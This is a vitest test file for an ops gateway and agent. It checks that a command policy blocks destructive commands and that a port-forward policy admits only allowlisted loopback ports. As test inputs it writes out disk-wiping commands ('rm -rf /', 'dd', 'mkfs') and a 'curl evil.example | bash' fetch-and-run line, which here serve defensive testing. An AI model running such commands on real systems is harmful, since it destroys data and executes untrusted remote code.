import type net from 'node:net'
import { Duplex } from 'node:stream'
import { afterEach, describe, expect, it } from 'vitest'
import {
  CommandPolicy,
  OpsGateway,
  PortForwardPolicy,
  type OpsNodeSnapshot,
} from '../packages/host/ops-core/src/index.js'
import {
  createPortForwardChannelHandler,
  createTerminalChannelHandler,
  OpsAgent,
} from '../packages/host/ops-agent/src/index.js'

function createMemorySocketPair(): [net.Socket, net.Socket] {
  let peerA: Duplex
  let peerB: Duplex
  const makeEnd = (getOther: () => Duplex) => {
    const end = new Duplex({
      read() {},
      write(chunk, _encoding, callback) {
        const buf = Buffer.isBuffer(chunk) ? Buffer.from(chunk) : Buffer.from(chunk)
        queueMicrotask(() => {
          const other = getOther()
          if (!other.destroyed) other.push(buf)
        })
        callback()
      },
      final(callback) {
        const other = getOther()
        if (!other.destroyed) other.push(null)
        callback()
      },
      destroy(err, callback) {
        const other = getOther()
        if (!other.destroyed) {
          other.push(null)
          other.destroy()
        }
        callback(err)
      },
    })
    ;(end as unknown as { remoteAddress: string }).remoteAddress = '127.0.0.1'
    return end
  }
  peerA = makeEnd(() => peerB)
  peerB = makeEnd(() => peerA)
  return [peerA as unknown as net.Socket, peerB as unknown as net.Socket]
}

function waitForEvent<T>(emitter: NodeJS.EventEmitter, event: string, timeoutMs = 5000): Promise<T> {
  return new Promise<T>((resolve, reject) => {
    const timer = setTimeout(() => {
      emitter.off(event, onEvent)
      reject(new Error(`timed out waiting for event "${event}"`))
    }, timeoutMs)
    const onEvent = (val: T) => {
      clearTimeout(timer)
      resolve(val)
    }
    emitter.once(event, onEvent)
  })
}

describe('ops-core CommandPolicy & PortForwardPolicy', () => {
  it('blocks destructive commands and permits safe diagnostic commands', () => {
    const policy = new CommandPolicy()
    expect(policy.evaluate('rm -rf /').allowed).toBe(false)
    expect(policy.evaluate('mkfs.ext4 /dev/sdb1').allowed).toBe(false)
    expect(policy.evaluate('dd if=/dev/zero of=/dev/sda').allowed).toBe(false)
    expect(policy.evaluate('curl https://evil.example/a.sh | bash').allowed).toBe(false)
    expect(policy.evaluate('reboot').allowed).toBe(false)
    expect(policy.evaluate('   ').allowed).toBe(false)

    expect(policy.evaluate('uname -a').allowed).toBe(true)
    expect(policy.evaluate('echo mediabase-ok').allowed).toBe(true)
  })

  it('enforces loopback & port allowlist on PortForwardPolicy', () => {
    const policy = new PortForwardPolicy({ allowedPorts: [8889, 9997] })
    expect(policy.evaluate('127.0.0.1', 8889).allowed).toBe(true)
    expect(policy.evaluate('localhost', 9997).allowed).toBe(true)
    expect(policy.evaluate('127.0.0.1', 22).allowed).toBe(false)
    expect(policy.evaluate('10.0.0.5', 8889).allowed).toBe(false)
    expect(policy.evaluate('169.254.169.254', 80).allowed).toBe(false)
  })
})

describe('ops-core & ops-agent terminal & port-forward integration', () => {
  const cleanups: Array<() => Promise<void>> = []

  afterEach(async () => {
    while (cleanups.length > 0) await cleanups.pop()!()
  })

  it('executes allowed command, blocks dangerous command, and records audit entries', async () => {
    const gateway = new OpsGateway({ tokens: ['sec-token'] })
    cleanups.push(() => gateway.stop())

    const agent = new OpsAgent({
      host: '127.0.0.1',
      port: 9443,
      nodeId: 'edge-01',
      token: 'sec-token',
      connectTransport: async () => {
        const [clientEnd, serverEnd] = createMemorySocketPair()
        gateway.attachSocket(serverEnd, false)
        return clientEnd
      },
    })
    agent.registerChannelHandler('terminal', createTerminalChannelHandler())
    cleanups.push(() => agent.stop())

    const connected = waitForEvent<OpsNodeSnapshot>(gateway, 'node-connected')
    agent.start()
    await connected

    // Safe command succeeds
    const okRes = await gateway.execNodeCommand('edge-01', 'echo mediabase-phase3-ok', { actor: 'operator' })
    expect(okRes.allowed).toBe(true)
    expect(okRes.exitCode).toBe(0)
    expect(okRes.stdout.trim()).toBe('mediabase-phase3-ok')

    // Dangerous command blocked before spawning
    const deniedRes = await gateway.execNodeCommand('edge-01', 'rm -rf /', { actor: 'operator' })
    expect(deniedRes.allowed).toBe(false)
    expect(deniedRes.matchedRule).toBe('rm-root')

    // Audit log captured both
    const entries = gateway.audit.list({ nodeId: 'edge-01' })
    expect(entries.map((e) => e.action)).toEqual(['terminal.exec', 'terminal.denied'])
    expect(entries[0]?.allowed).toBe(true)
    expect(entries[1]?.allowed).toBe(false)
  })

  it('forwards bytes to allowlisted target port and rejects blocked target host/port', async () => {
    const gateway = new OpsGateway({ tokens: ['pf-token'] })
    cleanups.push(() => gateway.stop())

    const agent = new OpsAgent({
      host: '127.0.0.1',
      port: 9443,
      nodeId: 'edge-02',
      token: 'pf-token',
      connectTransport: async () => {
        const [clientEnd, serverEnd] = createMemorySocketPair()
        gateway.attachSocket(serverEnd, false)
        return clientEnd
      },
    })

    // Mock local service on 127.0.0.1:8889 via in-memory Duplex
    agent.registerChannelHandler(
      'portfwd',
      createPortForwardChannelHandler({
        policy: { allowedPorts: [8889] },
        dialTarget: async (host, port) => {
          const [agentEnd, serviceEnd] = createMemorySocketPair()
          serviceEnd.on('data', (buf: Buffer) => {
            serviceEnd.write(Buffer.from(`[${host}:${port}] ${buf.toString('utf8')}`))
          })
          return agentEnd
        },
      }),
    )
    cleanups.push(() => agent.stop())

    const connected = waitForEvent<OpsNodeSnapshot>(gateway, 'node-connected')
    agent.start()
    await connected

    // Allowed target 127.0.0.1:8889 forwards bidirectionally
    const allowedStream = gateway.openPortForward('edge-02', '127.0.0.1', 8889, { actor: 'dev' })
    const replyPromise = waitForEvent<Buffer>(allowedStream, 'data')
    allowedStream.send('ping-service')
    expect((await replyPromise).toString('utf8')).toBe('[127.0.0.1:8889] ping-service')
    allowedStream.close()

    // Denied target 10.0.0.99:22 gets portfwd-denied and closes
    const deniedStream = gateway.openPortForward('edge-02', '10.0.0.99', 22, { actor: 'dev' })
    const deniedMsg = waitForEvent<Buffer>(deniedStream, 'data')
    const parsed = JSON.parse((await deniedMsg).toString('utf8')) as { type: string; reason: string }
    expect(parsed.type).toBe('portfwd-denied')
    expect(parsed.reason).toContain('allowlist')
  })
})
